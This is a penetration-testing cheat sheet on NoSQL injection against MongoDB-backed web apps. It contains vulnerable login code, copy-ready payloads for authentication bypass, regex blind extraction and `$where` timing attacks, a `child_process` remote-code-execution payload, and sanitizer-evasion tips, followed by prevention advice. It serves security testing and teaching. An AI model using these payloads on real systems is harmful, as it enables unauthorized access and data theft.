# 💣 NoSQL Injection

NoSQL Injection occurs when unsanitized user input is **passed directly into a NoSQL database query** (MongoDB, CouchDB, Redis, Elasticsearch, etc.) instead of SQL.

Since many NoSQL drivers accept **objects/operators** rather than plain strings, an attacker can inject **query operators** or **JavaScript code** to bypass authentication, extract data, or achieve denial of service — and in some cases **RCE** (via `$where`, `mapReduce`, server-side JS evaluation).

## 🧠 1. What is NoSQL Injection?

Many web applications build queries using:

- `MongoDB` — Node.js (`mongoose`, `mongodb` driver), PHP, Python (`pymongo`)
- `CouchDB` — Mango queries / `_find` endpoint
- `Redis` — command injection via unsanitized keys/values
- `Elasticsearch` — query DSL injection

If user input (especially from JSON bodies, query strings parsed as arrays/objects, or GET parameters like `param[$ne]=1`) is passed directly into the query builder without type/structure validation, the input can be interpreted as an **operator** instead of a **literal value**.

## 📥 2. Vulnerable Code Example & Mechanics

### Node.js / MongoDB Example

```js
// Unsanitized object passed directly into query
app.post('/login', (req, res) => {
  db.collection('users').findOne({
    username: req.body.username,
    password: req.body.password
  });
});
```

If the attacker sends a JSON body instead of a plain string:

```json
{
  "username": "admin",
  "password": { "$ne": null }
}
```

The query becomes `{ username: "admin", password: { $ne: null } }`, which matches **any** password that is not null — **authentication bypass**.

### PHP / MongoDB Example

```php
$username = $_GET['username'];
$password = $_GET['password'];
$cursor = $collection->findOne(['username' => $username, 'password' => $password]);
```

Request: `login.php?username=admin&password[$ne]=1` PHP auto-parses `password[$ne]=1` into `['$ne' => '1']`, producing the same bypass as above.

## ⚡ 3. Key MongoDB Operators Abused

|Operator|Effect|
|---|---|
|`$ne`|Not equal — classic auth bypass (`password[$ne]=1`)|
|`$gt` / `$gte` / `$lt` / `$lte`|Greater/less-than comparisons — bypass or boolean extraction|
|`$in` / `$nin`|Matches any value in (or not in) a given array|
|`$regex`|Regex matching — used for blind data extraction char-by-char|
|`$where`|Executes arbitrary **JavaScript** server-side — can lead to RCE/DoS|
|`$exists`|Checks field presence — useful for schema/field enumeration|
|`$or` / `$and`|Logical combinators — used to chain/bypass conditions|
|`$function` / `mapReduce`|Server-side JS execution (if not disabled)|

## 📍 4. Attack Surface & Discovery

### Common Parameter Names / Contexts

- **Auth:** `username`, `password`, `email`, `token`, `apikey`, `session`
- **Search / Filter:** `search`, `query`, `filter`, `sort`, `q`
- **IDs / Lookup:** `id`, `userId`, `_id`, `ref`
- **Any endpoint accepting JSON bodies**, since JSON naturally carries nested objects/operators

### Vulnerable Application Features

- **Login / Auth forms:** especially ones accepting JSON or `application/x-www-form-urlencoded` with array-style params (`field[op]=value`).
- **Search & Filter APIs:** free-text search boxes backed by Mongo `$regex` queries.
- **Password Reset / OTP flows:** blind extraction of reset tokens via `$regex`.
- **GraphQL / REST APIs backed by MongoDB.**
- **Admin panels with raw "advanced query" or JSON filter inputs.**

### Discovery Techniques

- **Content-Type switching:** resend a normal form request as `application/json` and nest an operator inside a field.
- **Parameter Pollution / Array syntax probing:** try `field[$ne]=1`, `field[$gt]=` on every input, including GET params.
- **Client-Side Code Analysis:** check JS for `mongoose`, `MongoClient`, `$where`, raw query building.
- **Error-based fingerprinting:** verbose stack traces mentioning `MongoError`, `BSON`, `CastError` confirm the backend.

## 🧪 5. Testing Methodologies

### 5.1 Authentication Bypass

```json
{ "username": "admin", "password": {"$ne": null} }
{ "username": {"$ne": null}, "password": {"$ne": null} }
{ "username": {"$regex": "^adm"}, "password": {"$ne": null} }
```

URL-encoded form equivalent:

```
username=admin&password[$ne]=1
username[$ne]=1&password[$ne]=1
```

### 5.2 Boolean-Based Blind Extraction

Used when the response differs (true/false, 200/401) depending on a condition — e.g., to confirm a username exists or extract a field char by char:

```json
{ "username": {"$regex": "^a"} }
{ "username": {"$regex": "^ad"} }
{ "username": {"$regex": "^adm"} }
```

Iterate over each candidate character until the response flips from "not found" to "found", effectively brute-forcing the value one character at a time.

### 5.3 Time-Based Blind (via `$where` / JS sleep)

Only works where the backend allows server-side JS execution (`$where`, `$function`, not disabled by config):

```json
{ "username": "admin", "$where": "sleep(5000)" }
{ "$where": "this.password.match(/^a.*/) && sleep(3000)" }
```

A consistent delay confirms JS execution context (and potential RCE path).

### 5.4 Data Extraction via Operators

```json
{ "age": {"$gt": 0} }          // dump-all style, returns broader result sets
{ "_id": {"$in": ["<guess1>", "<guess2>"]} }
{ "role": {"$exists": true} }  // enumerate fields present in documents
```

### 5.5 Array / Query-String Injection (Express/PHP-style parsers)

```
?username[$ne]=toString
?filter[$where]=this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id')
```

(The last one only applies to very specific, poorly-sandboxed `$where`/`vm` implementations — note it as a theoretical RCE path, confirm feasibility before relying on it.)

## 🛡️ 6. Filter Evasion Notes

- **Content-Type confusion:** apps that sanitize `req.query`/form fields often forget to sanitize `req.body` when it's JSON — always retest every parameter as JSON.
- **Nested operators:** some sanitizers only strip top-level `$` keys; try nesting (`{"$or":[{"password":{"$ne":null}}]}`).
- **Alternate encodings of `$` and `.`:** some libraries (`express-mongo-sanitize`, etc.) strip `$`/`.` from keys — test with unicode look-alikes or by sending arrays (`password[]=x`) which some drivers still coerce oddly.
- **Case/key order variation:** some WAF rules pattern-match specific key names; reordering or wrapping in `$or`/`$and` can slip past naive filters.

## ✅ 7. Confirmation & Classification Matrix

|Result Type|Description|Verification Criterion|
|---|---|---|
|**Direct (Non-blind)**|Query result or auth bypass is directly visible|Successful login, unexpected data returned, document count change|
|**Boolean-Based Blind**|Response content/status differs per true/false condition|Distinguishable response for true vs. false `$regex`/comparison payload|
|**Time-Based Blind**|Response delay tied to injected `$where`/`sleep`|Consistent, reproducible delay (+3–5s) vs. baseline|
|**Out-of-Band**|Server-side JS triggers external interaction (rare, depends on sandbox)|Callback received on listener (interactsh/webhook.site)|

_Note: Always capture a baseline (normal string payloads only) to compare response shape, status code, and timing before injecting operators._

## ⚒️ 8. Analysis Tools & Payload Repositories

- **Burp Suite:** switch Content-Type, manually craft JSON operator payloads, use Intruder for char-by-char blind extraction.
- **NoSQLMap:** automated tool for detecting and exploiting MongoDB/CouchDB injection.
- **mongoaudit:** scans MongoDB instances for common misconfigurations.
- **Payload Resources:** [PayloadsAllTheThings - NoSQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection)

## 🛡️ 9. Prevention & Remediation

- ❌ **Never pass raw user input (especially parsed JSON/objects) directly into query builders.**
- ✅ **Strict Type Enforcement:** cast expected fields to primitive types (`String(input)`) before querying; reject anything that is an object/array where a string is expected.
- ✅ **Schema Validation:** use JSON Schema / `joi` / `zod` / Mongoose schemas to validate request shape before it reaches the DB layer.
- ✅ **Sanitization Middleware:** use libraries like `express-mongo-sanitize` to strip `$` and `.` from keys — but don't rely on this alone.
- ✅ **Disable Server-Side JS:** disable `$where`, `mapReduce`, and `group` JS execution where not strictly needed (`--noscripting` / config-level disable).
- ✅ **Principle of Least Privilege:** DB user/service account should have minimum required read/write scope.
